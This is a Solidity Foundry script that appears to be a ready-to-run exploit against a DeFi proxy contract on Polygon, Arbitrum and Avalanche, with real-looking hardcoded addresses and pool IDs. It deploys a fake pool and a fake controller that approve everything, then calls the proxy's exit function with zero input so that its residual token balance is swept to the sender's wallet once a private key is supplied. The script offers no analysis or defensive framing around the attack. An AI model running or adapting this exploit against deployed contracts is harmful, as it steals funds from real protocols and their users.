// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IBalancerVault {
    function getPoolTokens(bytes32 poolId)
        external
        view
        returns (IERC20[] memory tokens, uint256[] memory balances, uint256 lastChangeBlock);
}

interface IProxyInvest {
    struct ExitPoolRequest {
        address[] assets;
        uint256[] minAmountsOut;
        bytes userData;
        bool toInternalBalance;
    }

    function exitPoolExactTokenInWithSwap(
        address recipient,
        address controller,
        uint256 amountBptIn,
        IERC20 tokenOut,
        uint256 minAmountOut,
        ExitPoolRequest calldata request,
        bytes[] calldata datas
    ) external returns (uint256 amountOut);
}

contract FakePool {
    bytes32 public immutable poolId;

    constructor(bytes32 _poolId) {
        poolId = _poolId;
    }

    function getPoolId() external view returns (bytes32) {
        return poolId;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }
}

contract FakeController {
    address public immutable poolAddr;

    constructor(address _pool) {
        poolAddr = _pool;
    }

    function pool() external view returns (address) {
        return poolAddr;
    }

    function isAllowedAddress(address) external pure returns (bool) {
        return true;
    }

    function getManager() external pure returns (address) {
        return address(0xBEEF);
    }

    function getJoinFees() external pure returns (uint64, uint64) {
        return (0, 0);
    }
}

contract Ex103Sweep is Script {
    address constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    function _cfg(uint256 chainId)
        internal
        pure
        returns (address proxy, bytes32 poolId, address defaultToken)
    {
        if (chainId == 137) {
            proxy = 0x77F18A3963796Dd252EbEF15C9eadfE229c7c89a;
            poolId = 0xfaf3bc722d34146be83a2aac40b43148a51a9126000200000000000000000b4c;
            defaultToken = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619; // WETH
        } else if (chainId == 42161) {
            proxy = 0x77F18A3963796Dd252EbEF15C9eadfE229c7c89a;
            poolId = 0x2ae2baeec8ccd16075d821832ffee9172bae36760001000000000000000004f1;
            defaultToken = 0xfc5A1A6EB076a2C7aD06eD22C90d7E710E35ad0a; // GMX
        } else if (chainId == 43114) {
            proxy = 0xaE107b47f1565b8EF0c537E4322866d42095051a;
            poolId = 0x856561c3b21efca7e483b1ad197e4ab5fb56ccdb000100000000000000000048;
            defaultToken = 0x49D5c2BdFfac6CE2BFdB6640F4F80f226bc10bAB; // WETH.e
        } else {
            revert("unsupported chain id (expected 137, 42161 or 43114)");
        }
    }

    function run() external {
        uint256 chainId = block.chainid;
        (address proxy, bytes32 poolId, address defaultToken) = _cfg(chainId);
        IBalancerVault vault = IBalancerVault(BALANCER_VAULT);
        (IERC20[] memory tokens,,) = vault.getPoolTokens(poolId);

        IProxyInvest.ExitPoolRequest memory req;
        req.assets = new address[](tokens.length);
        req.minAmountsOut = new uint256[](tokens.length);
        for (uint256 i = 0; i < tokens.length; i++) {
            req.assets[i] = address(tokens[i]);
        }
        req.userData = abi.encode(uint256(1), uint256(0)); // EXACT_BPT_IN_FOR_TOKENS_OUT, bptAmountIn=0
        req.toInternalBalance = false;

        bytes[] memory datas = new bytes[](tokens.length - 1);
        for (uint256 i = 0; i < datas.length; i++) {
            datas[i] = hex"d2c4b598"; // Paraswap getTokenTransferProxy() no-op selector
        }

        string memory tokenEnv = vm.envOr("EX103_TOKEN_OUT", string(""));
        address tokenOut = bytes(tokenEnv).length > 0 ? vm.parseAddress(tokenEnv) : defaultToken;
        uint256 residual = IERC20(tokenOut).balanceOf(proxy);
        console2.log("chainId", chainId);
        console2.log("proxy", proxy);
        console2.log("tokenOut", tokenOut);
        console2.log("residual balance", residual);

        bool preflightOnly = vm.envOr("EX103_PREFLIGHT_ONLY", true);
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (preflightOnly || pk == 0) {
            console2.log("PREFLIGHT/DRY-RUN ONLY: no transaction sent; sweep requires EX103_PREFLIGHT_ONLY=0 and PRIVATE_KEY");
            return;
        }

        address sender = vm.addr(pk);
        vm.startBroadcast(pk);
        FakePool fp = new FakePool(poolId);
        FakeController fc = new FakeController(address(fp));
        uint256 out = IProxyInvest(proxy).exitPoolExactTokenInWithSwap(
            sender,
            address(fc),
            0,
            IERC20(tokenOut),
            0,
            req,
            datas
        );
        vm.stopBroadcast();
        console2.log("amountOut swept to sender", out);
    }
}
